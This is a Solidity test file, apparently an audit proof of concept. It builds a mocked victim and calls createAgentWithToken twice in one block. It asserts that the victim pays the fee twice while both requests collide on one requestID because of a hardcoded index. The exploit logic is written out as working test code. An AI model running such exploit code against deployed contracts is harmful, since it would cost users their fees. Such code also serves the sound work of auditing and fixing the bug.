// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L07b1_r2 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() internal {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setupPayment();
        _fundVictim();

        _victim(VICTIM);
        _protocol(address(blueprint));

        // Same block, same user, same base64Proposal, different projectIds
        // (the same projectId cannot be reused: setProjectId has newProject).
        // Extreme projectId values per lane mutation.
        bytes32 p1 = bytes32(uint256(1));
        bytes32 p2 = bytes32(type(uint256).max);
        string memory proposal = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";

        vm.startPrank(VICTIM);
        bytes32 req1 =
            blueprint.createAgentWithToken(p1, proposal, dummyAddress, "https://a.crestal.network", address(mockToken));
        bytes32 req2 =
            blueprint.createAgentWithToken(p2, proposal, dummyAddress, "https://b.crestal.network", address(mockToken));
        vm.stopPrank();

        // Victim was charged the create-agent fee twice
        assertEq(mockToken.balanceOf(VICTIM), 800e18, "victim not charged for both requests");

        // Harmful outcome per claim: hardcoded index 0 makes the two paid
        // requests share one requestID, so the first request's data is
        // overwritten and only one request is serviceable.
        assertEq(req1, req2, "requestIDs do not collide; both requests independently serviceable");

        // If they did collide, only one pickup would be possible: worker takes
        // the single requestID and the second finalization would revert.
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(p1, req1);
    }
}
